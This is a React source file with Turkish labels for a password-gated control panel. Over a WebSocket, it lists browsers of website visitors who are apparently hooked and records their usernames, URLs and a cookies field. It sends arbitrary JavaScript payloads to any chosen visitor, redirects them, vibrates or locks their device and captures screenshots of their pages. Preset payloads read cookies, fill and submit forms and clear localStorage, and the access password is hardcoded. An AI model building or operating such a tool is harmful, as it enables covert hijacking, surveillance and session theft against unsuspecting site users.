import React, { useState, useEffect, useRef } from 'react';
import { Card, CardContent, CardHeader, CardTitle } from '@/components/ui/card';
import { Button } from '@/components/ui/button';
import { Input } from '@/components/ui/input';
import { Label } from '@/components/ui/label';
import { ScrollArea } from '@/components/ui/scroll-area';
import { Badge } from '@/components/ui/badge';
import { Tabs, TabsContent, TabsList, TabsTrigger } from '@/components/ui/tabs';
import { Alert, AlertDescription, AlertTitle } from '@/components/ui/alert';
import { Dialog, DialogContent, DialogHeader, DialogTitle } from '@/components/ui/dialog';
import { Users, Code, Lock, Vibrate, Camera, Globe, AlertCircle, X, Download, Search, Pause, Play, Pin } from 'lucide-react';
import { useToast } from '@/hooks/use-toast';

interface ConnectedClient {
  id: string;
  username: string;
  url: string;
  isOnline: boolean;
  socketId?: string;
  color?: string;
  cookies?: string;
  joinedAt?: number;
}

interface Screenshot {
  clientId: string;
  imageData: string;
  timestamp: number;
  title?: string;
  url?: string;
}

export default function ControlPanel() {
  const [ws, setWs] = useState<WebSocket | null>(null);
  const [clients, setClients] = useState<ConnectedClient[]>([]);
  const [selectedClient, setSelectedClient] = useState<string | null>(null);
  const [password, setPassword] = useState('');
  const [isAuthenticated, setIsAuthenticated] = useState(false);
  const [payload, setPayload] = useState('');
  const [redirectUrl, setRedirectUrl] = useState('');
  const [screenshots, setScreenshots] = useState<Screenshot[]>([]);
  const [showScreenshot, setShowScreenshot] = useState(false);
  const [savedPayloads, setSavedPayloads] = useState<{ name: string; code: string }[]>([]);
  const [clientColors, setClientColors] = useState<{ [key: string]: string }>({});
  const [searchQuery, setSearchQuery] = useState('');
  const [autoUpdate, setAutoUpdate] = useState(true);
  const [pinnedClients, setPinnedClients] = useState<Set<string>>(new Set());
  const [groupByUrl, setGroupByUrl] = useState(false);
  const [filterGuestOnly, setFilterGuestOnly] = useState(false);
  const [filterRegisteredOnly, setFilterRegisteredOnly] = useState(false);
  const { toast } = useToast();
  const wsRef = useRef<WebSocket | null>(null);
  const clientsRef = useRef<ConnectedClient[]>([]);
  const autoUpdateRef = useRef(autoUpdate);
  
  // autoUpdate değişikliğini takip et
  useEffect(() => {
    autoUpdateRef.current = autoUpdate;
  }, [autoUpdate]);
  
  // Örnek payload'lar
  const examplePayloads = [
    { name: 'Alert Mesajı', code: 'alert("Merhaba!");' },
    { name: 'Console Log', code: 'console.log("Test mesajı");' },
    { name: 'Sayfa Başlığı Değiştir', code: 'document.title = "Yeni Başlık";' },
    { name: 'Arka Plan Rengi', code: 'document.body.style.backgroundColor = "red";' },
    { name: 'Tüm Inputları Doldur', code: 'document.querySelectorAll("input[type=text]").forEach(i => i.value = "Test");' },
    { name: 'Form Submit', code: 'document.querySelector("form")?.submit();' },
    { name: 'Cookie Görüntüle', code: 'alert(document.cookie);' },
    { name: 'LocalStorage Temizle', code: 'localStorage.clear(); alert("LocalStorage temizlendi!");' }
  ];

  // Load saved data from localStorage
  useEffect(() => {
    const saved = localStorage.getItem('savedPayloads');
    if (saved) {
      setSavedPayloads(JSON.parse(saved));
    }
    const colors = localStorage.getItem('clientColors');
    if (colors) {
      setClientColors(JSON.parse(colors));
    }
  }, []);

  // Save client colors when changed
  useEffect(() => {
    if (Object.keys(clientColors).length > 0) {
      localStorage.setItem('clientColors', JSON.stringify(clientColors));
    }
  }, [clientColors]);

  useEffect(() => {
    if (!isAuthenticated) return;

    const protocol = window.location.protocol === 'https:' ? 'wss:' : 'ws:';
    const host = window.location.hostname === 'localhost' 
      ? 'localhost:5000' 
      : window.location.host;
    const wsUrl = `${protocol}//${host}/control-ws?panel=true`;
    console.log('[Control Panel] Connecting to:', wsUrl);
    
    const websocket = new WebSocket(wsUrl);
    
    websocket.onopen = () => {
      console.log('[Control Panel] WebSocket connected');
      toast({
        title: "Bağlantı kuruldu",
        description: "Control sistemine bağlandı",
      });
    };
    
    websocket.onmessage = (event) => {
      try {
        const data = JSON.parse(event.data);
        console.log('[Control Panel] Received:', data.type);
        
        switch(data.type) {
          case 'connectedClients':
            console.log('[Control Panel] Clients:', data.data);
            
            // Yeni bağlananları üste koy ve renk ata
            const updatedClients = data.data.map((client: ConnectedClient) => {
              // Önceki client bilgilerini koru
              const existingClient = clientsRef.current.find(c => c.id === client.id);
              if (existingClient?.joinedAt) {
                client.joinedAt = existingClient.joinedAt;
              } else {
                client.joinedAt = Date.now();
              }
              // Renk ata
              if (!clientColors[client.id]) {
                const colors = ['#ff6b6b', '#4ecdc4', '#45b7d1', '#96ceb4', '#feca57', '#ff9ff3', '#54a0ff', '#48dbfb', '#0abde3', '#ee5a24'];
                const randomColor = colors[Math.floor(Math.random() * colors.length)];
                setClientColors(prev => ({ ...prev, [client.id]: randomColor }));
              }
              client.color = clientColors[client.id];
              return client;
            });
            // Yeniden eskiye sırala
            updatedClients.sort((a: ConnectedClient, b: ConnectedClient) => {
              return (b.joinedAt || 0) - (a.joinedAt || 0);
            });
            
            // Otomatik güncelleme kapalıysa güncelleme yapma
            if (!autoUpdateRef.current) {
              console.log('[Control Panel] Auto-update disabled, skipping UI update');
              // Ref'i güncelle ama UI'yı değiştirme
              clientsRef.current = updatedClients;
              break;
            }
            
            setClients(updatedClients);
            clientsRef.current = updatedClients;
            break;
            
          case 'widgetResponse':
            if (data.data.type === 'payloadExecuted') {
              toast({
                title: data.data.success ? "Payload başarılı" : "Payload hatası",
                description: data.data.success ? "Kod başarıyla çalıştırıldı" : data.data.error,
                variant: data.data.success ? "default" : "destructive",
              });
            } else if (data.data.type === 'screenshotData') {
              // Ekran görüntüsü base64 olarak gelir
              if (data.data.screenshot) {
                const newScreenshot: Screenshot = {
                  clientId: data.clientId,
                  imageData: data.data.screenshot,
                  timestamp: Date.now(),
                  title: data.data.title,
                  url: data.data.url
                };
                setScreenshots(prev => [newScreenshot, ...prev]);
                setShowScreenshot(true);
                toast({
                  title: "Ekran görüntüsü alındı",
                  description: `${data.data.title || 'Başlıksız'} - ${data.data.url || 'URL bilinmiyor'}`,
                });
              }
            }
            break;
        }
      } catch (error) {
        console.error('[Control Panel] Message error:', error);
      }
    };
    
    websocket.onerror = (error) => {
      console.error('[Control Panel] WebSocket error:', error);
      toast({
        title: "Bağlantı hatası",
        description: "WebSocket bağlantısı kurulamadı",
        variant: "destructive",
      });
    };
    
    websocket.onclose = () => {
      console.log('[Control Panel] WebSocket disconnected');
      toast({
        title: "Bağlantı kesildi",
        description: "Control sisteminden bağlantı kesildi",
        variant: "destructive",
      });
    };
    
    setWs(websocket);
    wsRef.current = websocket;

    return () => {
      if (websocket.readyState === WebSocket.OPEN) {
        websocket.close();
      }
    };
  }, [isAuthenticated, toast]);

  const handleLogin = () => {
    if (password === '1q2w3e4r5t') {
      setIsAuthenticated(true);
      toast({
        title: "Giriş başarılı",
        description: "Kontrol paneline hoş geldiniz",
      });
    } else {
      toast({
        title: "Hatalı şifre",
        description: "Lütfen doğru şifreyi girin",
        variant: "destructive",
      });
    }
  };

  const sendPayload = () => {
    if (!ws || ws.readyState !== WebSocket.OPEN || !selectedClient || !payload) return;
    
    ws.send(JSON.stringify({
      type: 'sendPayload',
      clientId: selectedClient,
      payload: payload
    }));
    
    toast({
      title: "Payload gönderildi",
      description: "JavaScript kodu cliente gönderildi",
    });
  };

  const redirectClient = () => {
    if (!ws || ws.readyState !== WebSocket.OPEN || !selectedClient || !redirectUrl) return;
    
    const code = `window.location.href = '${redirectUrl}';`;
    ws.send(JSON.stringify({
      type: 'sendPayload',
      clientId: selectedClient,
      payload: code
    }));
    
    toast({
      title: "Yönlendirme başlatıldı",
      description: `Client ${redirectUrl} adresine yönlendiriliyor`,
    });
  };

  const vibrateClient = () => {
    if (!ws || ws.readyState !== WebSocket.OPEN || !selectedClient) return;
    
    ws.send(JSON.stringify({
      type: 'vibrate',
      clientId: selectedClient
    }));
    
    toast({
      title: "Titreşim gönderildi",
      description: "Client cihazı titreştirildi",
    });
  };

  const lockClient = () => {
    if (!ws || ws.readyState !== WebSocket.OPEN || !selectedClient) return;
    
    ws.send(JSON.stringify({
      type: 'lock',
      clientId: selectedClient
    }));
    
    toast({
      title: "Client kilitlendi",
      description: "Client arayüzü kilitlendi",
    });
  };

  // Random renk üret
  const getRandomColor = () => {
    const colors = ['#ff6b6b', '#4ecdc4', '#45b7d1', '#96ceb4', '#feca57', '#ff9ff3', '#54a0ff', '#48dbfb', '#0abde3', '#ee5a24', '#ff6348', '#ff9f43'];
    return colors[Math.floor(Math.random() * colors.length)];
  };

  // Client rengi değiştir
  const changeClientColor = (clientId: string) => {
    const newColor = getRandomColor();
    setClientColors(prev => ({ ...prev, [clientId]: newColor }));
    setClients(prev => prev.map(c => c.id === clientId ? { ...c, color: newColor } : c));
  };

  // Username güncelle
  const updateUsername = (clientId: string) => {
    const client = clients.find(c => c.id === clientId);
    if (!client || !ws || ws.readyState !== WebSocket.OPEN) return;
    
    ws.send(JSON.stringify({
      type: 'updateUsername',
      clientId: clientId
    }));
    
    toast({
      title: "Username güncelleme gönderildi",
      description: `${client.username} için username güncellemesi başlatıldı`,
    });
  };

  // Payload kaydet
  const savePayload = (name: string, code: string) => {
    const newPayload = { name, code };
    setSavedPayloads(prev => {
      const updated = [...prev, newPayload];
      localStorage.setItem('savedPayloads', JSON.stringify(updated));
      return updated;
    });
    toast({
      title: "Payload kaydedildi",
      description: name,
    });
  };

  // Payload sil
  const deletePayload = (index: number) => {
    setSavedPayloads(prev => {
      const updated = prev.filter((_, i) => i !== index);
      localStorage.setItem('savedPayloads', JSON.stringify(updated));
      return updated;
    });
  };

  const requestScreenshot = () => {
    if (!ws || ws.readyState !== WebSocket.OPEN || !selectedClient) return;
    
    ws.send(JSON.stringify({
      type: 'screenshot',
      clientId: selectedClient
    }));
    
    toast({
      title: "Ekran görüntüsü istendi",
      description: "Client'tan ekran görüntüsü alınıyor",
    });
  };

  const downloadScreenshot = (screenshot: Screenshot) => {
    const link = document.createElement('a');
    link.href = screenshot.imageData;
    link.download = `screenshot-${screenshot.clientId}-${screenshot.timestamp}.png`;
    document.body.appendChild(link);
    link.click();
    document.body.removeChild(link);
  };

  const getCurrentScreenshot = () => {
    return screenshots.find(s => s.clientId === selectedClient) || screenshots[0];
  };

  if (!isAuthenticated) {
    return (
      <div className="flex items-center justify-center min-h-screen bg-background">
        <Card className="w-[400px]">
          <CardHeader>
            <CardTitle>Kontrol Paneli Girişi</CardTitle>
          </CardHeader>
          <CardContent>
            <div className="space-y-4">
              <div>
                <Label htmlFor="password">Şifre</Label>
                <Input
                  id="password"
                  type="password"
                  value={password}
                  onChange={(e) => setPassword(e.target.value)}
                  onKeyPress={(e) => e.key === 'Enter' && handleLogin()}
                />
              </div>
              <Button onClick={handleLogin} className="w-full">
                Giriş Yap
              </Button>
            </div>
          </CardContent>
        </Card>
      </div>
    );
  }

  return (
    <div className="container mx-auto p-4 max-w-7xl">
      <div className="mb-6">
        <h1 className="text-3xl font-bold mb-2">Client Kontrol Paneli</h1>
        <p className="text-muted-foreground">Bağlı clientları yönetin ve kontrol edin</p>
      </div>

      {/* Ekran Görüntüsü Dialog */}
      <Dialog open={showScreenshot} onOpenChange={setShowScreenshot}>
        <DialogContent className="max-w-4xl max-h-[90vh] overflow-y-auto">
          <DialogHeader>
            <DialogTitle className="flex items-center justify-between">
              <span>Ekran Görüntüsü</span>
              {getCurrentScreenshot() && (
                <div className="flex gap-2">
                  <Button
                    variant="outline"
                    size="sm"
                    onClick={() => downloadScreenshot(getCurrentScreenshot()!)}
                  >
                    <Download className="h-4 w-4 mr-1" />
                    İndir
                  </Button>
                  <Button
                    variant="ghost"
                    size="sm"
                    onClick={() => setShowScreenshot(false)}
                  >
                    <X className="h-4 w-4" />
                  </Button>
                </div>
              )}
            </DialogTitle>
          </DialogHeader>
          {getCurrentScreenshot() && (
            <div className="space-y-4">
              <div className="text-sm text-muted-foreground">
                <p>Client: {getCurrentScreenshot()!.clientId}</p>
                <p>Başlık: {getCurrentScreenshot()!.title || 'Bilinmiyor'}</p>
                <p>URL: {getCurrentScreenshot()!.url || 'Bilinmiyor'}</p>
                <p>Tarih: {new Date(getCurrentScreenshot()!.timestamp).toLocaleString('tr-TR')}</p>
              </div>
              <div className="border rounded-lg overflow-hidden">
                <img 
                  src={getCurrentScreenshot()!.imageData} 
                  alt="Screenshot" 
                  className="w-full h-auto"
                />
              </div>
            </div>
          )}
        </DialogContent>
      </Dialog>

      <div className="grid grid-cols-1 lg:grid-cols-3 gap-6">
        <div className="lg:col-span-1">
          <Card>
            <CardHeader>
              <CardTitle className="flex items-center justify-between">
                <div className="flex items-center gap-2">
                  <Users className="h-5 w-5" />
                  Bağlı Clientlar ({clients.length})
                </div>
                <div className="flex gap-2">
                  <Button
                    size="sm"
                    variant={groupByUrl ? "default" : "outline"}
                    onClick={() => setGroupByUrl(!groupByUrl)}
                    title="URL'ye göre grupla"
                  >
                    <Globe className="h-4 w-4" />
                  </Button>
                  <Button
                  size="default"
                  variant={autoUpdate ? "destructive" : "default"}
                  onClick={() => {
                    const newAutoUpdate = !autoUpdate;
                    setAutoUpdate(newAutoUpdate);
                    autoUpdateRef.current = newAutoUpdate;
                    
                    if (newAutoUpdate) {
                      // Yeniden başlatıldığında güncel listeyi göster
                      setClients(clientsRef.current);
                      toast({
                        title: "Liste güncelleniyor",
                        description: "Otomatik güncelleme başlatıldı",
                      });
                    } else {
                      toast({
                        title: "Liste donduruldu",
                        description: "Otomatik güncelleme durduruldu",
                      });
                    }
                  }}
                  title={autoUpdate ? "Otomatik güncelleme açık" : "Otomatik güncelleme kapalı"}
                  className="gap-2"
                >
                  {autoUpdate ? (
                    <>
                      <Pause className="h-4 w-4" />
                      <span className="hidden sm:inline">Durdur</span>
                    </>
                  ) : (
                    <>
                      <Play className="h-4 w-4" />
                      <span className="hidden sm:inline">Başlat</span>
                    </>
                  )}
                </Button>
                </div>
              </CardTitle>
              <div className="mt-3 space-y-2">
                <div className="relative">
                  <Search className="absolute left-3 top-1/2 transform -translate-y-1/2 h-4 w-4 text-muted-foreground" />
                  <Input
                    placeholder="Client ara..."
                    value={searchQuery}
                    onChange={(e) => setSearchQuery(e.target.value)}
                    className="pl-9"
                  />
                </div>
                <div className="flex gap-2">
                  <Button
                    variant={filterGuestOnly ? "default" : "outline"}
                    size="sm"
                    className="flex-1 text-xs"
                    onClick={() => {
                      setFilterGuestOnly(!filterGuestOnly);
                      setFilterRegisteredOnly(false);
                    }}
                  >
                    Misafirler
                  </Button>
                  <Button
                    variant={filterRegisteredOnly ? "default" : "outline"}
                    size="sm"
                    className="flex-1 text-xs"
                    onClick={() => {
                      setFilterRegisteredOnly(!filterRegisteredOnly);
                      setFilterGuestOnly(false);
                    }}
                  >
                    Kayıtlılar
                  </Button>
                </div>
              </div>
            </CardHeader>
            <CardContent>
              <ScrollArea className="h-[600px]">
                <div className="space-y-2">
                  {(() => {
                    // Filtreleme
                    let filteredClients = clients.filter(client => {
                      const searchMatches = client.username.toLowerCase().includes(searchQuery.toLowerCase()) ||
                        client.url.toLowerCase().includes(searchQuery.toLowerCase());
                      
                      if (filterGuestOnly) {
                        return searchMatches && client.username.startsWith('guest_');
                      }
                      if (filterRegisteredOnly) {
                        return searchMatches && !client.username.startsWith('guest_');
                      }
                      return searchMatches;
                    });

                    // Sıralama
                    filteredClients.sort((a, b) => {
                      const aPinned = pinnedClients.has(a.id);
                      const bPinned = pinnedClients.has(b.id);
                      if (aPinned && !bPinned) return -1;
                      if (!aPinned && bPinned) return 1;
                      return (b.joinedAt || 0) - (a.joinedAt || 0);
                    });

                    // Gruplama
                    if (groupByUrl) {
                      const grouped = filteredClients.reduce((acc, client) => {
                        try {
                          const url = new URL(client.url);
                          const pathname = url.pathname.split('?')[0];
                          if (!acc[pathname]) {
                            acc[pathname] = [];
                          }
                          acc[pathname].push(client);
                        } catch {
                          if (!acc['unknown']) {
                            acc['unknown'] = [];
                          }
                          acc['unknown'].push(client);
                        }
                        return acc;
                      }, {} as Record<string, ConnectedClient[]>);

                      return Object.entries(grouped)
                        .sort(([, a], [, b]) => b.length - a.length)
                        .map(([pathname, groupClients]) => (
                          <div key={pathname} className="mb-4">
                            <div className="text-sm font-medium text-muted-foreground mb-2 flex items-center justify-between">
                              <span>{pathname === 'unknown' ? 'Bilinmeyen' : pathname} ({groupClients.length})</span>
                            </div>
                            <div className="space-y-2">
                              {groupClients.map((client) => (
                                <div
                                  key={client.id}
                                  className={`p-3 rounded-lg border cursor-pointer transition-colors ${
                                    selectedClient === client.id
                                      ? 'bg-primary/10 border-primary'
                                      : 'hover:bg-muted'
                                  }`}
                                  onClick={() => setSelectedClient(client.id)}
                                  style={{ borderLeft: `4px solid ${client.color || '#ccc'}` }}
                                >
                                  <div className="flex items-center justify-between">
                                    <div className="flex items-center gap-2">
                                      {pinnedClients.has(client.id) && (
                                        <Pin className="h-3 w-3 text-primary" />
                                      )}
                                      <div className="font-medium">
                                        {client.username.startsWith('guest_') 
                                          ? 'Misafir' 
                                          : client.username.replace(/_/g, ' ').replace(/\b\w/g, c => c.toUpperCase())}
                                      </div>
                                    </div>
                                    <div className="flex items-center gap-2">
                                      <Button
                                        variant="ghost"
                                        size="sm"
                                        onClick={(e) => {
                                          e.stopPropagation();
                                          const newPinned = new Set(pinnedClients);
                                          if (newPinned.has(client.id)) {
                                            newPinned.delete(client.id);
                                          } else {
                                            newPinned.add(client.id);
                                          }
                                          setPinnedClients(newPinned);
                                        }}
                                        className="h-7 w-7 p-0"
                                      >
                                        <Pin className={`h-3 w-3 ${pinnedClients.has(client.id) ? 'fill-primary' : ''}`} />
                                      </Button>
                                      <Badge variant={client.isOnline ? "default" : "secondary"}>
                                        {client.isOnline ? 'Çevrimiçi' : 'Çevrimdışı'}
                                      </Badge>
                                    </div>
                                  </div>
                                  <div className="text-xs text-muted-foreground mt-1 truncate">
                                    {client.url}
                                  </div>
                                </div>
                              ))}
                            </div>
                          </div>
                        ));
                    }

                    // Normal görünüm
                    return filteredClients.map((client) => (
                    <div
                      key={client.id}
                      className={`p-3 rounded-lg border cursor-pointer transition-colors ${
                        selectedClient === client.id
                          ? 'bg-primary/10 border-primary'
                          : 'hover:bg-muted'
                      }`}
                      onClick={() => setSelectedClient(client.id)}
                      style={{ borderLeft: `4px solid ${client.color || '#ccc'}` }}
                    >
                      <div className="flex items-center justify-between">
                        <div className="flex items-center gap-2">
                          {pinnedClients.has(client.id) && (
                            <Pin className="h-3 w-3 text-primary" />
                          )}
                          <div className="font-medium">
                            {client.username.startsWith('guest_') 
                              ? 'Misafir' 
                              : client.username.replace(/_/g, ' ').replace(/\b\w/g, c => c.toUpperCase())}
                          </div>
                        </div>
                        <div className="flex items-center gap-1">
                          <button
                            onClick={(e) => {
                              e.stopPropagation();
                              const newPinned = new Set(pinnedClients);
                              if (newPinned.has(client.id)) {
                                newPinned.delete(client.id);
                              } else {
                                newPinned.add(client.id);
                              }
                              setPinnedClients(newPinned);
                            }}
                            className="p-1 hover:bg-muted rounded"
                            title={pinnedClients.has(client.id) ? "Sabitlemeyi kaldır" : "Sabitle"}
                          >
                            <Pin className={`h-4 w-4 ${pinnedClients.has(client.id) ? 'text-primary' : 'text-muted-foreground'}`} />
                          </button>
                          <button
                            onClick={(e) => {
                              e.stopPropagation();
                              changeClientColor(client.id);
                            }}
                            className="w-6 h-6 rounded-full border-2 border-gray-300 hover:scale-110 transition-transform"
                            style={{ backgroundColor: client.color || '#ccc' }}
                            title="Renk değiştir"
                          />
                        </div>
                      </div>
                      <div className="text-sm text-muted-foreground flex items-center gap-1 mt-1">
                        <Globe className="h-3 w-3" />
                        {client.url.length > 50 ? client.url.substring(0, 50) + '...' : client.url}
                      </div>
                      <div className="flex items-center gap-2 mt-2">
                        <Badge variant={client.isOnline ? "default" : "secondary"}>
                          {client.isOnline ? 'Çevrimiçi' : 'Çevrimdışı'}
                        </Badge>
                        {client.joinedAt && (
                          <span className="text-xs text-muted-foreground">
                            {new Date(client.joinedAt).toLocaleTimeString('tr-TR')}
                          </span>
                        )}
                      </div>
                    </div>
                  ));
                  })()}
                </div>
              </ScrollArea>
            </CardContent>
          </Card>
        </div>

        <div className="lg:col-span-2">
          {selectedClient ? (
            <Card>
              <CardHeader>
                <CardTitle>Kontrol İşlemleri</CardTitle>
                <div className="mt-2 p-3 bg-muted rounded-lg">
                  <div className="text-sm space-y-1">
                    <div className="font-medium">Seçili Client:</div>
                    <div>ID: {selectedClient}</div>
                    <div>Username: {clients.find(c => c.id === selectedClient)?.username}</div>
                    <div>URL: {clients.find(c => c.id === selectedClient)?.url}</div>
                    <div className="flex items-center gap-2 mt-2">
                      <Button
                        size="sm"
                        variant="outline"
                        onClick={() => updateUsername(selectedClient)}
                      >
                        Kullanıcı Adı Güncelle
                      </Button>
                      <Button
                        size="sm"
                        variant="outline"
                        onClick={() => changeClientColor(selectedClient)}
                      >
                        Renk Değiştir
                      </Button>
                    </div>
                  </div>
                </div>
              </CardHeader>
              <CardContent>
                <Tabs defaultValue="payload">
                  <TabsList className="grid w-full grid-cols-4">
                    <TabsTrigger value="payload">Payload</TabsTrigger>
                    <TabsTrigger value="actions">Hızlı İşlemler</TabsTrigger>
                    <TabsTrigger value="redirect">Yönlendirme</TabsTrigger>
                    <TabsTrigger value="screenshots">Ekran Görüntüleri ({screenshots.filter(s => s.clientId === selectedClient).length})</TabsTrigger>
                  </TabsList>
                  
                  <TabsContent value="payload" className="space-y-4">
                    <div>
                      <Label htmlFor="payload">JavaScript Payload</Label>
                      <textarea
                        id="payload"
                        className="w-full h-32 p-3 border rounded-md font-mono text-sm bg-black text-white"
                        value={payload}
                        onChange={(e) => setPayload(e.target.value)}
                        placeholder="alert('Merhaba!');"
                      />
                    </div>
                    
                    <div className="space-y-2">
                      <div className="flex items-center justify-between">
                        <Label>Örnek Payload'lar</Label>
                        <div className="flex gap-2">
                          <Input
                            placeholder="Payload adı"
                            className="w-32"
                            id="payloadName"
                          />
                          <Button
                            size="sm"
                            variant="outline"
                            onClick={() => {
                              const nameInput = document.getElementById('payloadName') as HTMLInputElement;
                              if (nameInput?.value && payload) {
                                savePayload(nameInput.value, payload);
                                nameInput.value = '';
                              }
                            }}
                          >
                            Kaydet
                          </Button>
                        </div>
                      </div>
                      
                      <div className="grid grid-cols-2 gap-2">
                        {examplePayloads.map((example, index) => (
                          <Button
                            key={index}
                            size="sm"
                            variant="outline"
                            className="text-left justify-start"
                            onClick={() => setPayload(example.code)}
                          >
                            <Code className="mr-1 h-3 w-3" />
                            {example.name}
                          </Button>
                        ))}
                      </div>
                      
                      {savedPayloads.length > 0 && (
                        <div>
                          <Label className="text-sm">Kaydedilen Payload'lar</Label>
                          <div className="grid grid-cols-2 gap-2 mt-2">
                            {savedPayloads.map((saved, index) => (
                              <div key={index} className="flex items-center gap-1">
                                <Button
                                  size="sm"
                                  variant="secondary"
                                  className="flex-1 text-left justify-start"
                                  onClick={() => setPayload(saved.code)}
                                >
                                  <Code className="mr-1 h-3 w-3" />
                                  {saved.name}
                                </Button>
                                <Button
                                  size="sm"
                                  variant="ghost"
                                  onClick={() => deletePayload(index)}
                                >
                                  <X className="h-3 w-3" />
                                </Button>
                              </div>
                            ))}
                          </div>
                        </div>
                      )}
                    </div>
                    
                    <Button onClick={sendPayload} className="w-full">
                      <Code className="mr-2 h-4 w-4" />
                      Payload Gönder
                    </Button>
                  </TabsContent>
                  
                  <TabsContent value="actions" className="space-y-3">
                    <Button onClick={vibrateClient} className="w-full" variant="outline">
                      <Vibrate className="mr-2 h-4 w-4" />
                      Cihazı Titret
                    </Button>
                    <Button onClick={lockClient} className="w-full" variant="outline">
                      <Lock className="mr-2 h-4 w-4" />
                      Arayüzü Kilitle
                    </Button>
                    <Button onClick={requestScreenshot} className="w-full" variant="outline">
                      <Camera className="mr-2 h-4 w-4" />
                      Ekran Görüntüsü Al
                    </Button>
                  </TabsContent>
                  
                  <TabsContent value="redirect" className="space-y-4">
                    <div>
                      <Label htmlFor="redirectUrl">Yönlendirilecek URL</Label>
                      <Input
                        id="redirectUrl"
                        type="url"
                        value={redirectUrl}
                        onChange={(e) => setRedirectUrl(e.target.value)}
                        placeholder="https://example.com"
                      />
                    </div>
                    <Button onClick={redirectClient} className="w-full">
                      <Globe className="mr-2 h-4 w-4" />
                      Client'ı Yönlendir
                    </Button>
                  </TabsContent>
                  
                  <TabsContent value="screenshots" className="space-y-4">
                    <Button onClick={requestScreenshot} className="w-full" variant="default">
                      <Camera className="mr-2 h-4 w-4" />
                      Yeni Ekran Görüntüsü Al
                    </Button>
                    
                    <ScrollArea className="h-[400px]">
                      <div className="space-y-3">
                        {screenshots
                          .filter(s => s.clientId === selectedClient)
                          .map((screenshot, index) => (
                            <Card key={index} className="p-3 cursor-pointer hover:bg-muted/50"
                                  onClick={() => setShowScreenshot(true)}>
                              <div className="flex items-center justify-between">
                                <div className="flex-1">
                                  <p className="text-sm font-medium">
                                    {screenshot.title || 'Başlıksız Sayfa'}
                                  </p>
                                  <p className="text-xs text-muted-foreground">
                                    {new Date(screenshot.timestamp).toLocaleString('tr-TR')}
                                  </p>
                                  <p className="text-xs text-muted-foreground truncate">
                                    {screenshot.url || 'URL bilinmiyor'}
                                  </p>
                                </div>
                                <div className="flex gap-1">
                                  <Button
                                    variant="ghost"
                                    size="sm"
                                    onClick={(e) => {
                                      e.stopPropagation();
                                      downloadScreenshot(screenshot);
                                    }}
                                  >
                                    <Download className="h-4 w-4" />
                                  </Button>
                                </div>
                              </div>
                            </Card>
                          ))}
                        {screenshots.filter(s => s.clientId === selectedClient).length === 0 && (
                          <div className="text-center py-8 text-muted-foreground">
                            Bu client için henüz ekran görüntüsü alınmamış
                          </div>
                        )}
                      </div>
                    </ScrollArea>
                  </TabsContent>
                </Tabs>
              </CardContent>
            </Card>
          ) : (
            <Card>
              <CardContent className="flex flex-col items-center justify-center h-[400px] text-center">
                <AlertCircle className="h-12 w-12 text-muted-foreground mb-4" />
                <p className="text-lg font-medium">Client Seçilmedi</p>
                <p className="text-sm text-muted-foreground mt-2">
                  Kontrol etmek için sol taraftan bir client seçin
                </p>
              </CardContent>
            </Card>
          )}
        </div>
      </div>
    </div>
  );
}